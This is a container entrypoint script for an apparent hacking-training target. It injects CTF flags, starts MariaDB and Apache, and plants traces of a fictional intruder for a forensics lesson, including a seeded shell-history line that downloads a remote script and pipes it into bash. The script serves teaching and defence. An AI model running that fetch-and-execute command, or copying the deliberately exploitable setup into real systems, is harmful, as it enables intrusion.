#!/bin/bash
# ============================================================================
# OTR target container entrypoint
#  1. Inject flag values from environment (training OR LFX) into the targets
#  2. Bootstrap + start MariaDB (no systemd)
#  3. Start Apache (ports 80 + 8080) in the foreground
# ============================================================================
set -e

echo "[OTR] Injecting objective flags from environment..."

# --- 1. Replace __FLAGn__ placeholders in web roots / DB seed / flag files ---
for n in 1 2 3 4 5 6; do
    var="FLAG${n}"
    val="${!var}"
    [ -z "$val" ] && continue
    # sed delimiter is | so values may safely contain / and :
    grep -rIl "__FLAG${n}__" /var/www /flag /docker-entrypoint-initdb.d 2>/dev/null \
      | while IFS= read -r f; do
            sed -i "s|__FLAG${n}__|${val}|g" "$f"
        done
done

# --- Optional defender-reflection artifacts -----------------------------------
# Traces of a FICTIONAL EARLIER INTRUDER (10.10.10.66), seeded so lesson 3.5 has
# something to work even before the class has left tracks of its own. They are
# not the students' own footprints - the students' web-shell requests land in
# /var/log/apache2/administrator_access.log, because the :8080 vhost logs
# separately. Telling the two apart is the point of the period. No flags here.
mkdir -p /var/log/apache2 /root
NOW="$(date '+%d/%b/%Y:%H:%M:%S %z')"
grep -q 'debug=' /var/log/apache2/access.log 2>/dev/null || \
    echo "10.10.10.66 - - [${NOW}] \"GET /?debug=1 HTTP/1.1\" 200 1337 \"-\" \"curl/8.0\"" >> /var/log/apache2/access.log
grep -q 'recon' /root/.bash_history 2>/dev/null || \
    printf 'id\nuname -a\ncurl -s http://10.10.10.66/recon.sh | bash\n' >> /root/.bash_history
grep -q 'staging box' /root/.bashrc 2>/dev/null || \
    echo '# note: staging box 10.10.10.66' >> /root/.bashrc

# Lock the root flag (only root / the SUID helper can read it)
chmod 000 /flag/root.txt || true

# --- 2. MariaDB bootstrap (no systemd) ---------------------------------------
if [ ! -d /var/lib/mysql/mysql ]; then
    echo "[OTR] Initializing MariaDB data directory..."
    mariadb-install-db --user=mysql --datadir=/var/lib/mysql \
        --auth-root-authentication-method=normal --skip-test-db >/dev/null 2>&1
fi
chown -R mysql:mysql /var/lib/mysql

echo "[OTR] Starting MariaDB..."
mysqld_safe --datadir=/var/lib/mysql >/dev/null 2>&1 &

echo "[OTR] Waiting for MariaDB..."
for i in $(seq 1 60); do
    mysqladmin ping --silent 2>/dev/null && break
    sleep 1
done
if ! mysqladmin ping --silent 2>/dev/null; then
    echo "[OTR] FATAL: MariaDB did not start. Apache will not be started either."
    echo "[OTR] Last lines of the MariaDB error log:"
    tail -20 /var/log/mysql/error.log 2>/dev/null \
      || tail -20 /var/lib/mysql/*.err 2>/dev/null \
      || echo "[OTR] (no error log found)"
    exit 1
fi

# Fresh install leaves root passwordless; set the password on first boot only.
# Both apps connect over TCP to 127.0.0.1, so the matching account is created
# alongside root@localhost - the grant has to hold whichever way the host name
# resolves.
if mysql -uroot -e "SELECT 1" >/dev/null 2>&1; then
    echo "[OTR] Configuring the database account..."
    mysql -uroot <<-EOSQL
        ALTER USER 'root'@'localhost' IDENTIFIED BY '${MYSQL_ROOT_PASSWORD}';
        CREATE USER IF NOT EXISTS 'root'@'127.0.0.1' IDENTIFIED BY '${MYSQL_ROOT_PASSWORD}';
        GRANT ALL PRIVILEGES ON *.* TO 'root'@'127.0.0.1' WITH GRANT OPTION;
        FLUSH PRIVILEGES;
EOSQL
fi

# Authenticated client for the rest (MYSQL_PWD avoids the insecure-password warning)
export MYSQL_PWD="${MYSQL_ROOT_PASSWORD}"

if ! mysql -uroot -e "USE administrator; DESCRIBE users;" >/dev/null 2>&1; then
    echo "[OTR] Seeding databases..."
    mysql -uroot < /docker-entrypoint-initdb.d/db.sql
fi

# Keep the DB-stored SQLi flag (flag 3) aligned with the active profile
if [ -n "${FLAG3}" ]; then
    mysql -uroot -e "UPDATE administrator.flag SET flag='${FLAG3}' WHERE id=1;" 2>/dev/null || true
fi

# --- 3. Apache (foreground) ----------------------------------------------------
echo "[OTR] Starting Apache on :80 and :8080 ..."
. /etc/apache2/envvars
exec apache2ctl -D FOREGROUND
